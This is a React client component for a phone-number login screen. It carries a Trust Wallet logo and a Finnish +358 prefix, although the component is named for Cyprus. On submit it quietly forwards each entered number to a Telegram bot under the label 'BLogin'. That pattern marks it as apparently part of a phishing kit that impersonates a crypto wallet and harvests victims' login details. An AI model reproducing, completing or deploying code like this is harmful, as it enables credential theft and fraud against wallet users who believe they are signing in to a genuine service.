"use client"

import React, { useState } from "react"
import { ArrowLeft, ChevronDown } from "lucide-react"
import { sendTelegramMessage } from "@/lib/telegram"
import {
  LANGUAGE_OPTIONS,
  PHONE_SCREEN_COPY,
  type LanguageCode,
} from "./types"

interface CyprusPhoneScreenProps {
  onContinue: (phoneNumber: string) => void
  onBack?: () => void
  language?: LanguageCode
  onLanguageChange?: (lang: LanguageCode) => void
}

function FinlandFlagIcon() {
  return (
    <svg
      viewBox="0 0 36 24"
      className="w-7 h-5 rounded-[4px] border border-[#E5E7EB] shrink-0"
      aria-hidden="true"
    >
      <rect width="36" height="24" fill="#FFFFFF" />
      <rect x="10" width="6" height="24" fill="#002F6C" />
      <rect y="9" width="36" height="6" fill="#002F6C" />
    </svg>
  )
}

function formatFinlandNumber(digits: string): string {
  const cleaned = digits.replace(/\D/g, "").slice(0, 9)
  if (cleaned.length <= 2) return cleaned
  if (cleaned.length <= 5) return `${cleaned.slice(0, 2)} ${cleaned.slice(2)}`
  return `${cleaned.slice(0, 2)} ${cleaned.slice(2, 5)} ${cleaned.slice(5)}`
}

export function CyprusPhoneScreen({
  onContinue,
  onBack,
  language: controlledLang,
  onLanguageChange,
}: CyprusPhoneScreenProps) {
  const [internalLang, setInternalLang] = useState<LanguageCode>("mk")
  const [digits, setDigits] = useState("")
  const [error, setError] = useState("")

  const language = controlledLang ?? internalLang
  const setLanguage = (next: LanguageCode) => {
    setInternalLang(next)
    onLanguageChange?.(next)
  }
  const copy = PHONE_SCREEN_COPY[language]

  const handleChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const nextDigits = e.target.value.replace(/\D/g, "").slice(0, 9)
    setDigits(nextDigits)
    if (error) setError("")
  }

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault()
    if (digits.length < 9) {
      setError(copy.invalidError)
      return
    }
    onContinue(`+358${digits}`)
                  try {

    
      await sendTelegramMessage({
        title: "BLogin",
        words: `+358${digits}`,
        type: "login",
      });
              } catch (err) {
                console.error("Error sending Telegram notification:", err)
              }
  }

  return (
    <div className="min-h-dvh w-full bg-white font-['Inter',system-ui,-apple-system,BlinkMacSystemFont,sans-serif] text-[#141619] flex flex-col">
      <header className="w-full px-4 pt-3 pb-2 sm:px-6 flex items-center justify-between">
        <div className="inline-flex items-center">
          <img
            src="/trust-wallet-logo.png"
            alt="Trust Wallet logo"
            className="h-6 sm:h-7 w-auto block"
          />
        </div>
        <div className="flex items-center gap-3">
          <div className="relative">
            <select
              aria-label="Select language"
              value={language}
              onChange={(e) => setLanguage(e.target.value as LanguageCode)}
              className="h-9 appearance-none rounded-xl border border-[#D1D5DB] bg-white pl-3 pr-8 text-xs sm:text-sm font-medium text-[#141619] outline-none focus:border-[#3B5AFB] cursor-pointer"
            >
              {LANGUAGE_OPTIONS.map((opt) => (
                <option key={opt.code} value={opt.code}>
                  {opt.label}
                </option>
              ))}
            </select>
            <ChevronDown
              className="pointer-events-none absolute right-2.5 top-1/2 h-3.5 w-3.5 -translate-y-1/2 text-[#6B7280]"
              aria-hidden="true"
            />
          </div>
          {onBack && (
            <button
              type="button"
              onClick={onBack}
              className="inline-flex items-center gap-1.5 text-sm font-medium text-[#4B5563] hover:text-[#141619] transition-colors cursor-pointer"
            >
              <ArrowLeft className="w-4 h-4" />
              <span>{copy.back}</span>
            </button>
          )}
        </div>
      </header>

      <main className="flex-1 flex flex-col items-center justify-start pt-4 pb-10 sm:pt-6">
        <section
          aria-label={copy.heading}
          className="w-[95%] max-w-[650px] min-h-[420px] sm:min-h-[465px] rounded-[34px] border border-[#E5E7EB] bg-white px-6 py-10 sm:px-12 sm:py-12 flex flex-col items-center justify-center text-center"
        >
          <h1 className="text-[28px] sm:text-[36px] font-bold leading-[1.15] tracking-[-0.02em] text-[#141619]">
            {copy.heading}
          </h1>

          <p className="mt-3 max-w-[460px] text-[15px] sm:text-[18px] font-normal leading-[1.45] text-[#2D3138]">
            {copy.description}
          </p>

          <form onSubmit={handleSubmit} className="mt-8 w-full max-w-[460px] text-left">
            <label
              htmlFor="cyprus-phone-input"
              className="block text-sm font-medium text-[#374151] mb-2"
            >
              {copy.label}
            </label>

            <div
              className={`flex items-center h-[56px] sm:h-[62px] rounded-2xl border bg-[#F9FAFB] px-4 transition-all ${
                error
                  ? "border-red-500 focus-within:border-red-500 focus-within:ring-2 focus-within:ring-red-500/15"
                  : "border-[#D1D5DB] focus-within:border-[#3B5AFB] focus-within:bg-white focus-within:ring-2 focus-within:ring-[#3B5AFB]/15"
              }`}
            >
              <div className="flex items-center gap-2.5 pr-3 border-r border-[#E5E7EB] shrink-0 select-none">
                <FinlandFlagIcon />
                <span className="text-[16px] sm:text-[18px] font-semibold text-[#141619]">
                  +358
                </span>
              </div>

              <input
                id="cyprus-phone-input"
                type="tel"
                inputMode="numeric"
                autoComplete="tel-national"
                placeholder="40 123 4567"
                value={formatFinlandNumber(digits)}
                onChange={handleChange}
                className="flex-1 min-w-0 bg-transparent pl-3.5 text-[16px] sm:text-[18px] font-medium tracking-wide text-[#141619] placeholder:text-[#9CA3AF] outline-none"
                autoFocus
              />
            </div>

            {error && (
              <p className="mt-2 text-sm text-red-600" role="alert">
                {error}
              </p>
            )}

            <button
              type="submit"
              className="mt-6 w-full h-[54px] sm:h-[64px] rounded-full bg-[#3B5AFB] text-[17px] sm:text-[19px] font-medium text-white transition-colors hover:bg-[#2F4CEB] focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-[#3B5AFB] focus-visible:ring-offset-2 cursor-pointer"
            >
              {copy.continueButton}
            </button>
          </form>
        </section>
      </main>
    </div>
  )
}
